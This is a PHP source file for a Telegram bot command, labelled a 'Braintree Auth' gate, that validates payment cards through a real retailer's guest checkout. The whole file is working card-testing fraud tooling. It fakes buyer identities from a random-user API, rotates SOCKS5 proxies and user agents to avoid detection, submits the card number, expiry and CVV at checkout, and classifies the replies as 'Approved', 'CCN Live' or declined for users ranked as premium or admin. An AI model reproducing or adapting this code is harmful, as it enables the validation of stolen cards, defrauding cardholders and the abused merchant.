<?php 

list($cmd) = explode(" ", $message);
if($cmd == "/br" or $cmd == ".br" or $cmd == "!br"){
sendaction($chatId, typing);
$NameGater ='Braintree';
$gateway = '/br :'.$NameGater;
is_gateroff($NameGater);
is_premium();
deleteprm($userId);
Contador($gateway);

IS_BANNED($userId,$chatId,$message_id);
sendaction($chatId, typing);

deleteprm($userId);

$lista = substr($message, 4);

if(empty($lista)){
$lista = $r_msg;
}if(empty($lista)){
$lista = $q_msg;}

if(empty($lista)){
bot('sendMessage', [
                'chat_id' =>$chatId,
                'disable_web_page_preview' => true,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Security System
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Pasarela: <code>Braintree Auth</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! 🟩</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Format: <code>!br card|month|year|cvv</code>
━━━━━━━━━━━━━━━━</b>"
                ]);
        die();
}

$tiempo_inicial = microtime(true);

$card = json_encode(Parser1($lista));
$card = json_decode($card, true);
$cc = $card["card"];
$mes = $card["MES"];
$ano = $card["ANO"];
$cvv = $card["CVV"];
$valid = $card["valid"];

if($valid == "ERROR"){
reply_to($chatId,$message_id,$keyboard,"<b>Invalid format</b>");
die();
}

if(bannedbin(substr($cc, 0,6)) == true){
reply_to($chatId,$message_id,$keyboard,"<b>Bin Banned</b>.");
exit();
}

if ($gId == $Mi_Id) $Rank = "Owner";
elseif (verifiAdmin($userId)) $Rank = "Admin";
elseif (veritimepremium($userId)) $Rank = infouser($userId)['apodo'];
elseif (verifiCharAdmin($chatId)) $Rank = "Free User";
elseif (verifiUser($userId)) $Rank = "Free user";

is_Antispma($userId, $chatId, $messageId, $keyboard);
    
$res = bininfo(substr($cc, 0,6));
$type = $res['type'] ?? 'Unknown';
$bank = $res['bank'] ?? 'Unknown';
$brand = $res['brand'] ?? 'Unknown';
$scheme = $res['level'] ?? 'Unknown';
$country = $res['country'] ?? 'Unknown';
$emoji = $res['Emoji'] ?? '🏳️';

if($scheme == 'PREPAID'){
reply_to($chatId,$message_id,$keyboard,"<b>Bin PREPAID Banned</b>.");
die();
}

$messageidtoedit1 = bot('sendMessage', [
    'chat_id' =>$chatId,
    'disable_web_page_preview' => true,
'reply_to_message_id'=>$message_id,
'parse_mode'=>'HTML',
    'text' =>"<b>[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Braintree Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Status: <code>CHECKING... 🟨</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$username</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>"
]);

$messageidtoedit = capture(json_encode($messageidtoedit1), '"message_id":', ',');

antisppre($userId);
antispFree($userId);

$rotate = rotate();
$socks5 = socks5();

$json = @file_get_contents("https://randomuser.me/api/?nat=us");
$data = json_decode($json, true);
$user = $data["results"][0] ?? null;

if ($user) {
    $providers = array('gmail.com', 'hotmail.com', 'yahoo.com', 'outlook.com');
    $provider = $providers[array_rand($providers)];
    $email = strtolower($user["name"]["first"]) . '.' . strtolower($user["name"]["last"]) . rand(10,99) . '@' . $provider;
    $firstname = $user["name"]["first"];
    $lastname = $user["name"]["last"];
    $street = ($user["location"]["street"]["name"] ?? "Main St") . ' ' . ($user["location"]["street"]["number"] ?? rand(100,999));
    $zip = $user["location"]["postcode"] ?? "10001";
} else {
    $firstname = "John";
    $lastname = "Smith";
    $email = "john.smith" . rand(100,999) . "@gmail.com";
    $street = "123 Main St";
    $zip = "10001";
}

$cookies = tempnam(sys_get_temp_dir(), 'cookie');

$user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.84 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
];
  
$ua = $user_agents[array_rand($user_agents)];

if(strlen($ano) == 4){
    $ano = substr($ano, -2);
}

if(strlen($mes) == 1){
    $mes = "0".$mes;
}

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://www.ultraseat.com/air-lumbar-single-no-board?regioncheck=t');
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
$headers = array();
$headers[] = 'User-Agent: '.$ua.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Accept-Language: es-CL,es;q=0.8,en-US;q=0.5,en;q=0.3';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
$curl = curl_exec($ch);

if(curl_errno($ch) || empty($curl)) {
    bot('editMessageText',[
        'chat_id'=>$chatId,
        'disable_web_page_preview' => true,
        'message_id'=>$messageidtoedit,
        'text'=>"<b>[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Braintree Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Status: <code>Error</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Response: <code>Gateway timeout - Intenta nuevamente</code>
━━━━━━━━━━━━━━━━</b>",
    'parse_mode'=>'html',
    'reply_to_message_id'=> $message_id]);
    curl_close($ch);
    die();
}

$uid = getStr($curl, 'name  = "add_to_cart[', ']');

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://www.ultraseat.com/content.php?module=store&mode=7');
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: www.ultraseat.com';
$headers[] = 'User-Agent: '.$ua.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Accept-Language: es-CL,es;q=0.8,en-US;q=0.5,en;q=0.3';
$headers[] = 'Referer: https://www.ultraseat.com/air-lumbar-single-no-board';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://www.ultraseat.com';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'add_to_cart%5B'.$uid.'%5D%5Bqty%5D=1&add_to_cart%5B'.$uid.'%5D%5Buid%5D='.$uid.'&add_to_cart%5B'.$uid.'%5D%5Bproduct_id%5D=258&add_to_cart%5B'.$uid.'%5D%5Bforce_reload%5D=0&add_to_cart%5B'.$uid.'%5D%5Baction%5D=add_to_cart');
$curl = curl_exec($ch);
curl_close($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://www.ultraseat.com/content.php?module=store&mode=3');
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
$headers = array();
$headers[] = 'User-Agent: '.$ua.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Accept-Language: es-CL,es;q=0.8,en-US;q=0.5,en;q=0.3';
$headers[] = 'Referer: https://www.ultraseat.com/air-lumbar-single-no-board';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
$curl = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://www.ultraseat.com/content.php?module=8&mode=3');
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: www.ultraseat.com';
$headers[] = 'User-Agent: '.$ua.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Accept-Language: es-CL,es;q=0.8,en-US;q=0.5,en;q=0.3';
$headers[] = 'Referer: https://www.ultraseat.com/content.php?module=8&mode=3';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://www.ultraseat.com';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Baddress_book%5D%5Bselect%5D=new&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Bcompany%5D=&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Bname%5D='.$firstname.'+'.$lastname.'&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Baddress%5D='.urlencode($street).'&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Baddress_extended%5D=&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Bcity%5D=Duvall&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Bcountry%5D=2&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Bprovince%5D=62&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Bpostal_code%5D='.$zip.'&checkout%5Buser%5D%5Bcontact%5D%5Bshipping%5D%5Bphone%5D='.urlencode('(510) 238-7275').'&same_as_billing=on&shipping%5Bfirst_name%5D=&shipping%5Blast_name%5D=&shipping%5Baddress1%5D=&shipping%5Baddress2%5D=&shipping%5Bcity%5D=&shipping%5Bcountry%5D=840&shipping%5Bstate%5D=&shipping%5Bzip%5D=&payment_num=');
$curl = curl_exec($ch);
$transaction = getStr($curl, '<input type="hidden" name="checkout[payment][transaction]" value="', '"');

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://www.ultraseat.com/content.php?module=8&mode=3&step=3');
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: www.ultraseat.com';
$headers[] = 'User-Agent: '.$ua.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Accept-Language: es-CL,es;q=0.8,en-US;q=0.5,en;q=0.3';
$headers[] = 'Referer: https://www.ultraseat.com/content.php?module=8&mode=3&step=3';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://www.ultraseat.com';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'checkout%5Bshipping%5D%5Bmethod%5D=0&checkout%5Bshipping%5D%5Bfield%5D%5Bname%5D%5B6%5D%5B2%5D='.$firstname.'+'.$lastname.'&checkout%5Bshipping%5D%5Bfield%5D%5B6%5D%5B2%5D=&checkout%5Bshipping%5D%5Bfield%5D%5Bname%5D%5B6%5D%5B3%5D=Shipping+Account&checkout%5Bshipping%5D%5Bfield%5D%5B6%5D%5B3%5D=&checkout%5Bshipping_notes%5D%5Bnotes%5D=&checkout%5Buser%5D%5Bcontact%5D%5Bbilling%5D%5Baddress_book%5D%5Bselect%5D=same_as_shipping&checkout%5Bpo_number%5D=&checkout%5Bpayment%5D%5Bmethod_select%5D='.$transaction.'&checkout%5Bpayment%5D%5Btransaction%5D='.$transaction.'&checkout%5Bpayment%5D%5B'.$transaction.'%5D%5Bfield%5D%5B0%5D%5B1%5D='.$cc.'&checkout%5Bpayment%5D%5B'.$transaction.'%5D%5Bfield%5D%5B0%5D%5B2%5D%5Bm%5D='.$mes.'&checkout%5Bpayment%5D%5B'.$transaction.'%5D%5Bfield%5D%5B0%5D%5B2%5D%5By%5D='.$ano.'&checkout%5Bpayment%5D%5B'.$transaction.'%5D%5Bfield%5D%5B0%5D%5B3%5D='.$cvv.'&checkout%5Buser%5D%5Banonymous%5D=guest&checkout%5Buser%5D%5Bguest%5D%5Bemail%5D='.urlencode($email).'&secret=&submit_step=true&action=1');
$curl = curl_exec($ch);
$secret = getStr($curl, '<input value="', '" name = "secret" id="secret" type = "hidden" />');

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://www.ultraseat.com/content.php?module=8&mode=3&step=4');
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: www.ultraseat.com';
$headers[] = 'User-Agent: '.$ua.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Accept-Language: es-CL,es;q=0.8,en-US;q=0.5,en;q=0.3';
$headers[] = 'Referer: https://www.ultraseat.com/content.php?module=8&mode=3&step=4';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://www.ultraseat.com';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'submit_step=true&secret='.$secret.'');
$curl = curl_exec($ch);

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://www.ultraseat.com/content.php?module=8&mode=3&step=5');
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: www.ultraseat.com';
$headers[] = 'User-Agent: '.$ua.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Accept-Language: es-CL,es;q=0.8,en-US;q=0.5,en;q=0.3';
$headers[] = 'Referer: https://www.ultraseat.com/content.php?module=8&mode=3&step=5';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://www.ultraseat.com';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'submit_step=true&secret='.$secret.'');
$result2 = curl_exec($ch);
curl_close($ch);

$mgs = trim(getStr($result2, '<div class="error">', '</div>'));
$mgs = str_replace('           ', '', $mgs);

$tiempo_final = microtime(true);
$tiempo = $tiempo_final - $tiempo_inicial;
$tiempo = substr($tiempo, 0, 4);

if(strpos($result2, "because Transaction Declined: (483) DECLINED* REFER CALL TO ISSUE=")){ 
$status = "Approved! 🟩";
$response = "CCN Live - Refer Call";
}elseif (strpos($result2, 'Your order is confirmed') || (strpos($result2,"Thank_you"))) {
$status = "Approved! 🟩";
$response = "Order Confirmed";
}elseif (strpos($result2, "card_error_authentication_required") ||(strpos($result2,'three_d_secure_redirect'))){ 
$status = "Declined 🔴";
$response = "3D Secure Required";
}elseif (strpos($result2, "Error updating default payment method. Your card was declined.")){ 
$status = "Declined 🔴";
$response = "Card Declined";
}elseif (strpos($result2, "do_not_honor")){ 
$status = "Declined 🔴";
$response = "Do Not Honor";
}elseif ((strpos($result2, "Your card does not support this type of purchase.")) || (strpos($result2, "transaction_not_allowed"))){
$status = "Declined 🔴";
$response = "Transaction Not Allowed";
}elseif ((strpos($result2, "pickup_card")) || (strpos($result2, "lost_card")) || (strpos($result2, "stolen_card"))){
$status = "Declined 🔴";
$response = "Lost/Stolen Card";
}elseif ((strpos($result2, "fraudulent")) || (strpos($result2, "fraudulent card"))){
$status = "Declined 🔴";
$response = "Fraudulent Card";
}elseif ((strpos($result2, 'Your card has expired.')) || (strpos($result2, 'expired_card'))){
$status = "Declined 🔴";
$response = "Expired Card";
}elseif ((strpos($result2, 'The card number is incorrect.')) || (strpos($result2, 'Your card number is incorrect.')) || (strpos($result2, 'incorrect_number'))){
$status = "Declined 🔴";
$response = "Incorrect Number";
}elseif (strpos($result2, "generic_decline")){
$status = "Declined 🔴";
$response = "Generic Decline";
}elseif (strpos($result2, "insufficient_funds")){
$status = "CCN Live 🟩";
$response = "Insufficient Funds";
}elseif (!empty($mgs)){
$status = "Declined 🔴";
$response = "$mgs";
}else{
$status = "Error";
$response = "Gateway Error - Retry";
}

@unlink($cookies);

bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Braintree Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Status: <code>$status</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Response: <code>$response</code>
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Time: <code>{$tiempo}s</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$username</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);

}
